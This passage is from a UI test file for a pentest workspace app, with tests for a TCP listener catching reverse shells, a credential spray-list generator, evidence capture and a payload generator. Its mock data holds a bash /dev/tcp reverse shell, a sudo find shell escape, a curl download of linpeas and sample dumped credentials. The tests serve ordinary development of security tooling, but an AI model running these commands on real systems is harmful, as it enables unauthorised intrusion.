      const syncMenuItem = screen.getByRole('tab', { name: /Storage & Sync/i });
      fireEvent.click(syncMenuItem);

      // Verify Settings opens on the Storage & Sync tab
      expect(screen.getByRole('tabpanel', { name: /Storage & Sync Settings/i })).toBeInTheDocument();

      // 2. Verify vault storage path and telemetry details are rendered
      expect(await screen.findByText(/doubleagent\.vault/i)).toBeInTheDocument();
      expect(await screen.findByText(/IN SYNC/i)).toBeInTheDocument();

      // 3. Verify Cloud Sync Conflicts section shows detected file
      expect(screen.getByText('doubleagent.sync-conflict-20261110.vault')).toBeInTheDocument();

      // 4. Test Relocate Vault File
      const relocateInput = screen.getByPlaceholderText(/e\.g\. C:\\Users\\YourName\\Google Drive/i);
      fireEvent.change(relocateInput, { target: { value: 'D:\\CloudSync\\doubleagent.vault' } });
      const relocateBtn = screen.getByRole('button', { name: /Relocate Vault/i });
      fireEvent.click(relocateBtn);

      await waitFor(() => {
        expect(relocatedPath).toBe('D:\\CloudSync\\doubleagent.vault');
      });

      // 5. Test Review & Merge detected cloud conflict file
      const reviewMergeBtn = screen.getByRole('button', { name: /Review & Merge/i });
      fireEvent.click(reviewMergeBtn);

      // Verify Vault Conflict Modal opens with conflict telemetry and diffs
      const conflictModal = await screen.findByRole('dialog', { name: /Vault Merge Conflict Resolution/i });
      expect(conflictModal).toBeInTheDocument();
      expect(screen.getByText(/1 PENDING/i)).toBeInTheDocument();
      expect(screen.getByText(/2 NON-CONFLICTING ITEMS/i)).toBeInTheDocument();
      expect(screen.getByText('Ares Prod Server')).toBeInTheDocument();
      expect(screen.getByText('192.168.1.100:22 (deploy)')).toBeInTheDocument();
      expect(screen.getByText('192.168.1.100:2222 (root)')).toBeInTheDocument();

      // Select "Keep Both" resolution
      const keepBothBtn = screen.getByRole('button', { name: /Keep Both \(Rename Synced\)/i });
      fireEvent.click(keepBothBtn);

      // Apply merge
      const applyBtn = screen.getByRole('button', { name: /Apply Resolutions/i });
      fireEvent.click(applyBtn);

      await waitFor(() => {
        expect(resolvedMap['host-1']).toBe('both');
        expect(cleanupFileCalled).toBe(true);
        expect(screen.queryByRole('dialog', { name: /Vault Merge Conflict Resolution/i })).not.toBeInTheDocument();
      });
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('supports PuTTY and Termius session scanning, parsing, previewing, and vault importing (F-30)', async () => {
    let executedOptions: unknown = null;

    const mockScanResult = {
      sourceType: 'putty_reg',
      totalFound: 2,
      hosts: [
        {
          label: 'PuTTY Prod Server',
          address: '10.50.0.1',
          port: 22,
          username: 'deploy',
          group: 'Production',
          forwardRules: [{ type: 'L', bindPort: 8080, targetHost: 'localhost', targetPort: 80 }],
          alreadyExist: false,
        },
        {
          label: 'PuTTY Existing Host',
          address: '10.50.0.2',
          port: 22,
          username: 'root',
          alreadyExist: true,
        },
      ],
      groups: ['Production'],
    };

    const mockExecuteResult = {
      hostsImported: 2,
      groupsCreated: 1,
      keysImported: 0,
      tunnelsConfigured: 1,
    };

    const mockApi = {
      ScanLocalPuTTYSessions: async () => mockScanResult,
      ParsePuTTYRegContent: async () => mockScanResult,
      ParseTermiusContent: async () => mockScanResult,
      ExecuteImport: async (options: unknown) => {
        executedOptions = options;
        return mockExecuteResult;
      },
      GetVaultHosts: async () => [],
      GetVaultGroups: async () => [],
      GetVaultIdentities: async () => [],
      GetForwardRules: async () => [],
      GetActiveTunnels: async () => [],
    };

    (window as unknown as { go?: { main?: { App?: typeof mockApi } } }).go = {
      main: { App: mockApi },
    };

    try {
      render(<App />);

      // 1. Open Settings -> Config Migration -> Import PuTTY / Termius (F-30)
      fireEvent.click(screen.getByRole('button', { name: /Settings/i }));
      fireEvent.click(screen.getByRole('tab', { name: /Config Migration/i }));
      const openImportModalBtn = screen.getByRole('button', { name: /Import PuTTY \/ Termius/i });
      fireEvent.click(openImportModalBtn);

      // Verify Import Dialog opens
      const importModal = screen.getByRole('dialog', { name: 'Import PuTTY and Termius Sessions' });
      expect(importModal).toBeInTheDocument();

      // 2. Click "Scan Local PuTTY Sessions (Registry)"
      const scanBtn = screen.getByRole('button', { name: /Scan Local PuTTY Sessions/i });
      fireEvent.click(scanBtn);

      // Verify discovered telemetry and table rows
      expect(await screen.findByText('2 HOSTS')).toBeInTheDocument();
      expect(screen.getByText('PuTTY Prod Server')).toBeInTheDocument();
      expect(screen.getByText('10.50.0.1:22')).toBeInTheDocument();
      expect(screen.getByText('In Vault')).toBeInTheDocument();
      expect(screen.getByText('1 Tunnels')).toBeInTheDocument();

      // 3. Click Import Selected button
      const importBtn = screen.getByRole('button', { name: /Import Selected/i });
      fireEvent.click(importBtn);

      // Verify execution succeeded and status message displayed
      await waitFor(() => {
        expect(executedOptions).not.toBeNull();
        expect(screen.getByText(/Migration Complete/i)).toBeInTheDocument();
      });

      // 4. Close dialog
      const closeBtn = screen.getByRole('button', { name: /Close Import Dialog/i });
      fireEvent.click(closeBtn);
      expect(screen.queryByRole('dialog', { name: 'Import PuTTY and Termius Sessions' })).not.toBeInTheDocument();
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('supports Raw TCP Socket Client & Inbound Listener Engine with Line Buffering and auto-spawned reverse shell tabs (F-31)', async () => {
    let dialedConfig: { host: string; port: number; lineMode: boolean; lineEnding: string } | null = null;
    let stoppedListenerId = '';
    const activeListenersList = [
      {
        id: 'listener-1',
        port: 4444,
        bindAddress: '0.0.0.0',
        status: 'listening' as const,
        startedAt: new Date().toISOString(),
        totalCatches: 2,
      },
    ];

    let registeredEventListener: ((data: unknown) => void) | null = null;

    (window as unknown as { go?: unknown }).go = {
      main: {
        App: {
          HealthCheck: vi.fn().mockResolvedValue({
            name: 'DoubleAgent',
            version: '0.1.0',
            milestone: 'F-31',
            vaultLocked: false,
            vaultInitialized: true,
          }),
          GetVaultSummary: vi.fn().mockResolvedValue({
            groups: [],
            hosts: [],
            identities: [],
            keys: [],
            proxyProfiles: [],
            snippets: [],
          }),
          ConnectRawTcp: vi.fn().mockImplementation((cfg) => {
            dialedConfig = cfg;
            return Promise.resolve('raw-tcp-sess-100');
          }),
          StartRawTcpListener: vi.fn().mockImplementation((cfg) => {
            return Promise.resolve({
              id: 'listener-2',
              port: cfg.port,
              bindAddress: cfg.bindAddress,
              status: 'listening',
              startedAt: new Date().toISOString(),
              totalCatches: 0,
            });
          }),
          StopRawTcpListener: vi.fn().mockImplementation((id: string) => {
            stoppedListenerId = id;
            return Promise.resolve();
          }),
          ListRawTcpListeners: vi.fn().mockImplementation(() => Promise.resolve(activeListenersList)),
        },
      },
    };

    (window as unknown as { runtime?: unknown }).runtime = {
      EventsOn: vi.fn().mockImplementation((eventName: string, cb: (data: unknown) => void) => {
        if (eventName === 'raw-tcp:incoming') {
          registeredEventListener = cb;
        }
        return vi.fn();
      }),
    };

    try {
      render(<App />);

      // Wait for app to render
      expect(screen.getByLabelText('DoubleAgent Workspace')).toBeInTheDocument();

      // 1. Open Raw TCP modal via Terminals dropdown
      const toolsMenuBtn = screen.getByRole('button', { name: /^Terminals/i });
      fireEvent.click(toolsMenuBtn);
      const rawTcpToolBtn = screen.getByText(/Raw TCP \/ Netcat/i);
      fireEvent.click(rawTcpToolBtn);

      // Verify Raw TCP modal opens
      expect(await screen.findByText(/Raw TCP Socket & Listener/i)).toBeInTheDocument();

      // 2. Click Quick Preset "Redis [6379]"
      const redisPresetBtn = screen.getByRole('button', { name: /Redis \[6379\]/i });
      fireEvent.click(redisPresetBtn);

      // Click "CONNECT RAW TCP"
      const connectBtn = screen.getByRole('button', { name: /CONNECT RAW TCP/i });
      fireEvent.click(connectBtn);

      // Verify ConnectRawTcp was called with port 6379 and lineMode true
      await waitFor(() => {
        expect(dialedConfig).not.toBeNull();
        expect(dialedConfig?.port).toBe(6379);
        expect(dialedConfig?.lineMode).toBe(true);
      });

      // Verify newly spawned tab header with TCP: 127.0.0.1:6379
      const tabHeaders = await screen.findAllByText(/TCP:\s*127\.0\.0\.1:6379/i);
      expect(tabHeaders.length).toBeGreaterThanOrEqual(1);
      // Verify Raw TCP HUD telemetry strip in terminal view
      expect(screen.getByText('PROTO: RAW-TCP')).toBeInTheDocument();
      expect(screen.getByText(/LINE MODE: ON/i)).toBeInTheDocument();

      // 3. Test Inbound Listener mode
      // Re-open Raw TCP modal
      fireEvent.click(screen.getByRole('button', { name: /^Terminals/i }));
      fireEvent.click(screen.getByText(/Raw TCP \/ Netcat/i));

      // Switch to Listener tab
      const listenerTabBtn = screen.getByRole('button', { name: /Inbound Listener/i });
      fireEvent.click(listenerTabBtn);

      // Verify existing active listener is displayed
      expect(await screen.findByText('0.0.0.0:4444')).toBeInTheDocument();
      expect(screen.getByText(/CATCHES:/i)).toBeInTheDocument();

      // Stop listener
      const stopListenerBtn = screen.getByRole('button', { name: /STOP LISTENER/i });
      fireEvent.click(stopListenerBtn);
      await waitFor(() => {
        expect(stoppedListenerId).toBe('listener-1');
      });

      // Close modal
      const closeDialogBtn = screen.getByRole('button', { name: /Close dialog/i });
      fireEvent.click(closeDialogBtn);

      // 4. Test simulated incoming catch event (auto-spawn tab)
      expect(registeredEventListener).not.toBeNull();
      act(() => {
        registeredEventListener?.({
          sessionId: 'raw-tcp-in-caught-999',
          listenerId: 'listener-1',
          listenerPort: 4444,
          remoteAddr: '10.10.10.150:51234',
        });
      });

      // Verify auto-spawned incoming shell tab
      const caughtTabs = await screen.findAllByText(/TCP :4444 <- 10\.10\.10\.150:51234/i);
      expect(caughtTabs.length).toBeGreaterThanOrEqual(1);
      expect(screen.getAllByText(/TTY UPGRADE/i).length).toBeGreaterThanOrEqual(1);
    } finally {
      delete (window as unknown as { go?: unknown }).go;
      delete (window as unknown as { runtime?: unknown }).runtime;
    }
  });

  it('supports Pentest Credential Pool, Spray List Generator, and Lockout Guard (F-36, F-40)', async () => {
    const mockEngagements = [
      {
        id: 'eng-bank-1',
        name: 'Bank Audit 2026',
        scope: '10.0.0.0/8',
        timeframe: 'Q4 2026',
        lockoutPolicy: {
          maxAttemptsPerUser: 3,
          lockoutWindowMinutes: 30,
          enforceDelaySeconds: 600,
          warningThresholdPercent: 66,
        },
        isActive: true,
        createdAt: '2026-11-10T12:00:00Z',
        updatedAt: '2026-11-10T12:00:00Z',
      },
    ];

    const mockCredentials = [
      {
        id: 'cred-1',
        engagementId: 'eng-bank-1',
        category: 'plaintext' as const,
        label: 'Domain Controller Admin',
        username: 'da_admin',
        secret: 'BankSecret2026!',
        realm: 'CORP.LOCAL',
        source: 'lsass',
        capturedAt: '2026-11-10T12:00:00Z',
      },
      {
        id: 'cred-2',
        engagementId: 'eng-bank-1',
        category: 'plaintext' as const,
        label: 'SQL Service Account',
        username: 'svc_sql',
        secret: 'Summer2026!',
        realm: 'CORP.LOCAL',
        source: 'mimikatz',
        capturedAt: '2026-11-10T12:00:00Z',
      },
    ];

    try {
      (window as unknown as { go: unknown }).go = {
        main: {
          App: {
            ListEngagements: vi.fn().mockResolvedValue(mockEngagements),
            GetActiveEngagement: vi.fn().mockResolvedValue(mockEngagements[0]),
            ListCredentials: vi.fn().mockResolvedValue(mockCredentials),
            SaveCredential: vi.fn().mockResolvedValue(undefined),
            DeleteCredential: vi.fn().mockResolvedValue(undefined),
            SaveEngagement: vi.fn().mockResolvedValue(undefined),
            SetActiveEngagement: vi.fn().mockResolvedValue(undefined),
            ExportSprayList: vi.fn().mockImplementation(() =>
              Promise.resolve({
                content: 'da_admin:BankSecret2026!\nsvc_sql:Summer2026!',
                lineCount: 2,
                uniqueUsers: 2,
                uniquePasswords: 2,
                warning: {
                  exceedsPolicy: false,
                  severity: 'warning' as const,
                  message: 'Lockout warning: 2 attempts approaches threshold',
                  totalCombinations: 4,
                  MaxAttemptsPerAccount: 2,
                  PolicyLimit: 3,
                },
              })
            ),
          },
        },
      };

      render(<App />);

      // 1. Open Engagement menu -> Credential Pool & Spray Lists
      const engMenuBtn = screen.getByRole('button', { name: /^Engagement$/i });
      fireEvent.click(engMenuBtn);
      const credToolBtn = screen.getByText(/Credential Pool & Spray Lists/i);
      fireEvent.click(credToolBtn);

      // 2. Verify modal opened
      expect(await screen.findByText(/CREDENTIAL STORE & SPRAY LISTS/i)).toBeInTheDocument();

      // 3. Switch to Credential Pool tab and verify credentials listed in table
      const poolTabBtn = screen.getByRole('button', { name: /Credential Pool/i });
      fireEvent.click(poolTabBtn);
      expect(await screen.findByText('CORP.LOCAL\\da_admin')).toBeInTheDocument();
      expect(screen.getByText('CORP.LOCAL\\svc_sql')).toBeInTheDocument();

      // 4. Switch to Spray Generator tab
      const sprayTabBtn = screen.getByRole('button', { name: /Spray Generator/i });
      fireEvent.click(sprayTabBtn);

      // Verify generated output and lockout warning rendered
      expect(await screen.findByText(/LOCKOUT GUARD WARNING/i)).toBeInTheDocument();
      expect(screen.getByText(/Lockout warning: 2 attempts approaches threshold/i)).toBeInTheDocument();

      // 5. Verify defensive lockout policy and wordlist preset rendered in Spray Generator
      expect(screen.getByText(/DEFENSIVE LOCKOUT POLICY & SPRAY GUARD/i)).toBeInTheDocument();
      expect(screen.getByRole('button', { name: /RockYou Sample/i })).toBeInTheDocument();

      // 6. Close modal
      const closeBtn = screen.getByRole('button', { name: /Close dialog/i });
      fireEvent.click(closeBtn);
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('supports Pentest Evidence Vault, Findings, Categories, and Report Export (F-18)', async () => {
    const mockEngagement = {
      id: 'eng-evi-1',
      name: 'Corpo Red Team 2026',
      scope: '10.20.0.0/16',
      timeframe: 'Nov 2026',
      lockoutPolicy: {
        maxAttemptsPerUser: 3,
        lockoutWindowMinutes: 30,
        enforceDelaySeconds: 600,
        warningThresholdPercent: 66,
      },
      isActive: true,
      createdAt: '2026-11-10T12:00:00Z',
      updatedAt: '2026-11-10T12:00:00Z',
    };

    const mockEvidence = [
      {
        id: 'evi-1',
        engagementId: 'eng-evi-1',
        category: 'Privilege Escalation',
        title: 'Sudo NOPASSWD find binary',
        type: 'text' as const,
        content: 'sudo find . -exec /bin/sh \\; -quit',
        severity: 'critical' as const,
        source: 'manual',
        tags: ['privesc', 'sudo'],
        capturedAt: '2026-11-10T12:30:00Z',
      },
      {
        id: 'evi-2',
        engagementId: 'eng-evi-1',
        category: 'Open Ports/Services',
        title: 'Discovered HTTP & SSH Ports',
        type: 'table' as const,
        content: JSON.stringify({
          headers: ['Port', 'Service', 'State'],
          rows: [['22', 'ssh', 'open'], ['80', 'http', 'open']],
        }),
        severity: 'info' as const,
        source: 'nmap',
        tags: ['recon'],
        capturedAt: '2026-11-10T12:35:00Z',
      },
    ];

    const mockCategories = [
      'Credentials',
      'Open Ports/Services',
      'Vulnerabilities',
      'Privilege Escalation',
      'Lateral Movement',
      'Sensitive Data',
      'Web',
      'Active Directory',
    ];

    (window as unknown as { go: unknown }).go = {
      main: {
        App: {
          GetActiveEngagement: vi.fn().mockResolvedValue(mockEngagement),
          ListEvidence: vi.fn().mockResolvedValue(mockEvidence),
          GetEvidenceCategories: vi.fn().mockResolvedValue(mockCategories),
          SaveEvidence: vi.fn().mockResolvedValue(undefined),
          DeleteEvidence: vi.fn().mockResolvedValue(undefined),
          AddEvidenceCategory: vi.fn().mockResolvedValue(undefined),
          GetEvidenceTemplates: vi.fn().mockResolvedValue([]),
          ListFindings: vi.fn().mockResolvedValue([]),
          GetFindingTemplates: vi.fn().mockResolvedValue([]),
        },
      },
    };

    try {
      render(<App />);

      // 1. Open Engagement menu -> Report Studio
      const engMenuBtn = screen.getByRole('button', { name: /^Engagement$/i });
      fireEvent.click(engMenuBtn);
      const studioBtn = screen.getByText(/Report Studio \(Evidence, Findings & Reports\)/i);
      fireEvent.click(studioBtn);

      // 2. Verify Report Studio opened directly on Evidence Inbox
      expect(await screen.findByText('REPORT STUDIO')).toBeInTheDocument();
      expect(await screen.findByText('Sudo NOPASSWD find binary')).toBeInTheDocument();
      expect(screen.getByText('Discovered HTTP & SSH Ports')).toBeInTheDocument();
      expect(document.querySelector('.report-sev-badge.sev-critical')).toHaveTextContent('CRITICAL');
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('supports Top Bar Engagement switcher, New Engagement Modal, and Host-to-Engagement scope encapsulation (F-36)', async () => {
    const mockEngagements = [
      {
        id: 'eng-corp-1',
        name: 'Megacorp Security Audit',
        scope: '10.50.0.0/16, corp.internal',
        timeframe: 'Nov 2026',
        lockoutPolicy: {
          maxAttemptsPerUser: 4,
          lockoutWindowMinutes: 25,
          enforceDelaySeconds: 300,
          warningThresholdPercent: 75,
        },
        isActive: true,
        createdAt: '2026-11-10T12:00:00Z',
        updatedAt: '2026-11-10T12:00:00Z',
      },
    ];

    const mockVault = {
      groups: [],
      hosts: [
        {
          id: 'host-corp-1',
          label: 'DC01 Primary Domain Controller',
          address: '10.50.1.10',
          effectivePort: 22,
          effectiveUser: 'Administrator',
          tags: ['ad', 'windows'],
          color: '#ef4444',
          favorite: false,
          keepaliveSecs: 30,
          groupId: '',
          identityId: '',
          engagementId: 'eng-corp-1',
        },
        {
          id: 'host-global-1',
          label: 'Personal Raspberry Pi',
          address: '192.168.1.50',
          effectivePort: 22,
          effectiveUser: 'pi',
          tags: ['lab'],
          color: '#10b981',
          favorite: false,
          keepaliveSecs: 30,
          groupId: '',
          identityId: '',
          engagementId: '',
        },
      ],
      keys: [],
      identities: [],
      proxyProfiles: [],
      snippets: [],
      totpRecords: [],
    };

    const saveEngagementSpy = vi.fn().mockResolvedValue(undefined);
    const setActiveEngagementSpy = vi.fn().mockResolvedValue(undefined);
    const assignHostSpy = vi.fn().mockResolvedValue(undefined);

    try {
      (window as unknown as { go: unknown }).go = {
        main: {
          App: {
            HealthCheck: vi.fn().mockResolvedValue({
              vaultLocked: false,
              vaultInitialized: true,
              passwordless: false,
              quickUnlockReady: false,
            }),
            GetVaultSummary: vi.fn().mockResolvedValue(mockVault),
            ListEngagements: vi.fn().mockResolvedValue(mockEngagements),
            GetActiveEngagement: vi.fn().mockResolvedValue(mockEngagements[0]),
            SetActiveEngagement: setActiveEngagementSpy,
            SaveEngagement: saveEngagementSpy,
            AssignHostToEngagement: assignHostSpy,
          },
        },
      };

      render(<App />);

      // 1. Verify Top Bar controls exist
      const engagementSelect = await screen.findByRole('button', { name: /Select Active Engagement/i });
      expect(engagementSelect).toBeInTheDocument();
      const engElements = await screen.findAllByText(/Megacorp Security Audit/i);
      expect(engElements.length).toBeGreaterThanOrEqual(2);

      expect(screen.queryByRole('button', { name: /\+ New Engagement/i })).not.toBeInTheDocument();

      const engToolsMenuBtn = screen.getByRole('button', { name: /^Engagement$/i });
      expect(engToolsMenuBtn).toBeInTheDocument();

      // 2. Open Engagement Tools dropdown and verify actions
      fireEvent.click(engToolsMenuBtn);
      expect(screen.getByText(/Target Scope & Hub/i)).toBeInTheDocument();
      expect(screen.getByText(/Export \.daeng Package/i)).toBeInTheDocument();
      expect(screen.queryByText(/Edit Scope & Lockout Policy/i)).toBeNull();

      // 3. Open New Engagement Modal from Engagement Selector dropdown
      fireEvent.click(engagementSelect);
      fireEvent.click(screen.getByRole('menuitem', { name: /New Engagement/i }));
      expect(await screen.findByText(/New Pentest Engagement/i)).toBeInTheDocument();
      expect(screen.getByPlaceholderText(/External Security Assessment/i)).toBeInTheDocument();
      expect(screen.getByPlaceholderText(/Target subnets, IPs, hostnames/i)).toBeInTheDocument();

      // Close New Engagement modal
      const cancelBtn = screen.getByRole('button', { name: /Cancel/i });
      fireEvent.click(cancelBtn);

      // 4. Verify Host Sidebar Strict Encapsulation:
      // With active engagement and scope filter on, in-scope DC01 is visible
      expect(await screen.findByText('DC01 Primary Domain Controller')).toBeInTheDocument();
      // Global host should be encapsulated and not shown in active customer engagement
      expect(screen.queryByText('Personal Raspberry Pi')).not.toBeInTheDocument();

      // Toggle to All Vault Hosts
      const toggleScopeBtn = screen.getByRole('button', { name: /In-Scope Only/i });
      fireEvent.click(toggleScopeBtn);
      expect(await screen.findByText('Personal Raspberry Pi')).toBeInTheDocument();
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('reorganizes Engagement, Terminals, View, and Networking & Pivoting dropdowns, opens Route Health as a workspace view, and provides File Transfer Helper in sidebar', async () => {
    const startServerSpy = vi.fn().mockResolvedValue({
      id: 'srv-1',
      name: 'HTTP Staging :8000',
      kind: 'builtin',
      directory: 'C:\\Tools',
      bindAddress: '0.0.0.0',
      port: 8000,
      enableUpload: true,
      useTLS: false,
      status: 'running',
      startedAt: '2026-11-16T11:00:00Z',
      servedCount: 0,
      uploadCount: 0,
      recentEvents: [],
    });
    const listHostedFilesSpy = vi.fn().mockImplementation(async (dir: string) => {
      if (dir === 'C:\\Tools\\linux') {
        return [
          {
            name: 'linpeas.sh',
            relPath: 'linpeas.sh',
            fullPath: 'C:\\Tools\\linux\\linpeas.sh',
            isDir: false,
            size: 2048,
            modTime: '2026-11-16T10:00:00Z',
          },
        ];
      }
      return [
        {
          name: 'linux',
          relPath: 'linux',
          fullPath: 'C:\\Tools\\linux',
          isDir: true,
          size: 0,
          modTime: '2026-11-16T10:00:00Z',
        },
        {
          name: 'nc.exe',
          relPath: 'nc.exe',
          fullPath: 'C:\\Tools\\nc.exe',
          isDir: false,
          size: 4096,
          modTime: '2026-11-16T10:00:00Z',
        },
      ];
    });

    try {
      (window as unknown as { go: unknown }).go = {
        main: {
          App: {
            HealthCheck: vi.fn().mockResolvedValue({
              vaultLocked: false,
              vaultInitialized: true,
              passwordless: false,
              quickUnlockReady: false,
            }),
            GetDefaultStagingDirectory: vi.fn().mockResolvedValue('C:\\Tools'),
            GetLocalNetworkIPs: vi.fn().mockResolvedValue([
              { interface: 'tun0', ip: '10.10.14.8', cidr: '10.10.14.8/23', isVpn: true },
            ]),
            ListFileTransferServers: vi.fn().mockResolvedValue([]),
            ListHostedTransferFiles: listHostedFilesSpy,
            HashHostedTransferFile: vi.fn().mockResolvedValue({
              name: 'linpeas.sh',
              relPath: 'linpeas.sh',
              fullPath: 'C:\\Tools\\linux\\linpeas.sh',
              isDir: false,
              size: 2048,
              sha256: 'deadbeef',
              md5: 'cafebabe',
              modTime: '2026-11-16T10:00:00Z',
            }),
            GenerateFileTransferCommands: vi.fn().mockResolvedValue({
              filename: 'linpeas.sh',
              url: 'http://10.10.14.8:8000/linpeas.sh',
              localIp: '10.10.14.8',
              port: 8000,
              methods: [
                {
                  id: 'curl-disk',
                  targetOs: 'linux',
                  category: 'download',
                  title: 'cURL',
                  command: 'curl -O http://10.10.14.8:8000/linpeas.sh',
                  notes: 'Direct HTTP download',
                },
              ],
            }),
            StartFileTransferServer: startServerSpy,
            ListActiveManagedListeners: vi.fn().mockResolvedValue([]),
            ListActivePivotInstances: vi.fn().mockResolvedValue([]),
          },
        },
      };

      render(<App />);
      expect(await screen.findByLabelText('DoubleAgent Workspace')).toBeInTheDocument();

      // Top bar has no DoubleAgent wordmark logo, no + button beside Engagement selector, and no pinning UI
      const headerEl = document.querySelector('header.app-header') as HTMLElement;
      expect(within(headerEl).queryByAltText('DoubleAgent Logo')).not.toBeInTheDocument();
      expect(screen.queryByRole('button', { name: /\+ New Engagement/i })).not.toBeInTheDocument();
      expect(document.querySelectorAll('.nav-pin-btn').length).toBe(0);
      expect(document.querySelectorAll('.nav-pinned-btn').length).toBe(0);

      // 1. Engagement dropdown has no tunnels & routing items
      fireEvent.click(screen.getByRole('button', { name: /^Engagement$/i }));
      const engMenu = screen.getByRole('menu', { name: /Engagement Specific Tools Menu/i });
      expect(within(engMenu).queryByText(/Port Forwarding/i)).not.toBeInTheDocument();
      expect(within(engMenu).queryByText(/Proxy Profiles/i)).not.toBeInTheDocument();
      expect(within(engMenu).queryByText(/Pivoting Engine/i)).not.toBeInTheDocument();

      // 2. Terminals dropdown no longer contains Port Forwarding, Proxy Profiles, Pivoting Engine, Route Health Check, or SFTP
      fireEvent.click(screen.getByRole('button', { name: /Terminals/i }));
      const termMenu = screen.getByRole('menu', { name: /Terminals Menu/i });
      expect(within(termMenu).queryByText(/Port Forwarding/i)).not.toBeInTheDocument();
      expect(within(termMenu).queryByText(/Proxy Profiles/i)).not.toBeInTheDocument();
      expect(within(termMenu).queryByText(/Pivoting Engine/i)).not.toBeInTheDocument();
      expect(within(termMenu).queryByText(/Route Health Check/i)).not.toBeInTheDocument();
      expect(within(termMenu).queryByText(/SFTP File Browser/i)).not.toBeInTheDocument();

      // 3. Networking & Pivoting dropdown holds Port Forwarding, Proxy Profiles, and Pivoting Engine
      fireEvent.click(screen.getByRole('button', { name: /Networking & Pivoting/i }));
      const netMenu = screen.getByRole('menu', { name: /Networking and Pivoting Menu/i });
      expect(within(netMenu).getByRole('menuitem', { name: 'Port Forwarding' })).toBeInTheDocument();
      expect(within(netMenu).getByRole('menuitem', { name: 'Proxy Profiles' })).toBeInTheDocument();
      expect(within(netMenu).getByRole('menuitem', { name: 'Pivoting Engine' })).toBeInTheDocument();

      // 4. View menu contains SFTP File Browser and Route Health Check Dashboard, opening Route Health as a workspace view
      fireEvent.click(screen.getByRole('button', { name: /^View/i }));
      const viewMenu = screen.getByRole('menu', { name: 'View Menu' });
      expect(within(viewMenu).getByRole('menuitem', { name: 'SFTP File Browser' })).toBeInTheDocument();
      const routeHealthBtn = within(viewMenu).getByRole('menuitem', { name: 'Route Health Check Dashboard' });
      fireEvent.click(routeHealthBtn);

      expect(await screen.findByRole('region', { name: 'Route Health Check' })).toBeInTheDocument();
      expect(screen.queryByRole('dialog', { name: 'Route Health Check' })).not.toBeInTheDocument();

      // 5. File Transfer Helper in sidebar lets you browse folders, select files, and start staging server
      const transferBtn = screen.getByRole('button', { name: 'File Transfer Helper Panel' });
      fireEvent.click(transferBtn);

      expect(await screen.findByText('nc.exe')).toBeInTheDocument();
      fireEvent.click(screen.getByText('linux'));
      expect(await screen.findByText('linpeas.sh')).toBeInTheDocument();
      fireEvent.click(screen.getByText('linpeas.sh'));

      await waitFor(() => {
        expect(screen.getByText(/curl -O http:\/\/10\.10\.14\.8:8000\/linpeas\.sh/)).toBeInTheDocument();
      });

      fireEvent.click(screen.getByRole('button', { name: /Start HTTP Server \(:8000\)/i }));
      await waitFor(() => {
        expect(startServerSpy).toHaveBeenCalledWith(
          expect.objectContaining({
            kind: 'builtin',
            directory: 'C:\\Tools\\linux',
            port: 8000,
          })
        );
      });
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('opens Payload Generator from the left sidebar, loads external templates, and renders payload previews', async () => {
    const renderPayloadMock = vi.fn(async (opts: { templateId: string; lhost: string; lport: number }) => ({
      templateId: opts.templateId,
      rawCommand: 'bash -i >& /dev/tcp/{{LHOST}}/{{LPORT}} 0>&1',
      rendered: `bash -i >& /dev/tcp/${opts.lhost}/${opts.lport} 0>&1`,
      encoding: 'none',
      opsecWarnings: [],
      resolvedVars: { LHOST: opts.lhost, LPORT: String(opts.lport) },
    }));

    (window as unknown as { go?: unknown }).go = {
      main: {
        App: {
          GetAppStatus: async () => ({
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: true,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({ groups: [], hosts: [], identities: [] }),
          ListPayloadTemplates: async () => [
            {
              id: 'tmpl-bash-tcp',
              name: 'Bash Interactive Reverse',
              os: 'linux',
              shell: 'bash',
              kind: 'reverse',
              defaultPort: 443,
              command: 'bash -i >& /dev/tcp/{{LHOST}}/{{LPORT}} 0>&1',
            },
          ],
          GetLocalNetworkIPs: async () => [
            { interface: 'tun0', ip: '10.10.14.99', isVpn: true },
          ],
          RenderPayload: renderPayloadMock,
        },
      },
    };

    try {
      render(<App initialLocked={false} />);

      const payloadPanelBtn = screen.getByRole('button', { name: 'Payload Generator Panel' });
      fireEvent.click(payloadPanelBtn);

      expect(await screen.findByText('Bash Interactive Reverse')).toBeInTheDocument();
      await waitFor(() => {
        expect(screen.getByText('bash -i >& /dev/tcp/10.10.14.99/443 0>&1')).toBeInTheDocument();
      });

      const lportInput = screen.getByLabelText('Sidebar Payload LPORT');
      fireEvent.change(lportInput, { target: { value: '8443' } });

      await waitFor(() => {
        expect(screen.getByText('bash -i >& /dev/tcp/10.10.14.99/8443 0>&1')).toBeInTheDocument();
      });
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('filters Command Snippets and Snippet Chains in the left sidebar by tags (F-15, F-16)', async () => {
    (window as unknown as { go?: unknown }).go = {
      main: {
        App: {
          HealthCheck: async () => ({
            name: 'DoubleAgent',
            version: '0.1.0',
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: true,
            quickUnlockReady: false,
          }),
          GetAppStatus: async () => ({
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: true,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({
            groups: [],
            hosts: [],
            identities: [],
            keys: [],
            proxyProfiles: [],
            snippets: [
              {
                id: 'sn-recon',
                name: 'Port Sweep',
                body: 'ss -tulpn',
                tags: ['recon', 'linux'],
                confirmBeforeRun: false,
              },
              {
                id: 'sn-privesc',
                name: 'SUID Check',
                body: 'find / -perm -4000',
                tags: ['privesc', 'linux'],
                confirmBeforeRun: true,
              },
            ],
            snippetChains: [
              {
                id: 'ch-web',
                name: 'Web Foothold Chain',
                targetOs: 'linux',
                tags: ['web', 'initial'],
                steps: [{ id: 's1', title: 'Step 1', command: 'curl -I http://target', confirmBeforeRun: true, stopOnError: true }],
                stopOnError: true,
                autoRunWithoutPrompt: false,
              },
              {
                id: 'ch-pivot',
                name: 'Internal Pivot Chain',
                targetOs: 'linux',
                tags: ['pivot', 'lateral'],
                steps: [{ id: 's1', title: 'Step 1', command: 'ip route', confirmBeforeRun: true, stopOnError: true }],
                stopOnError: true,
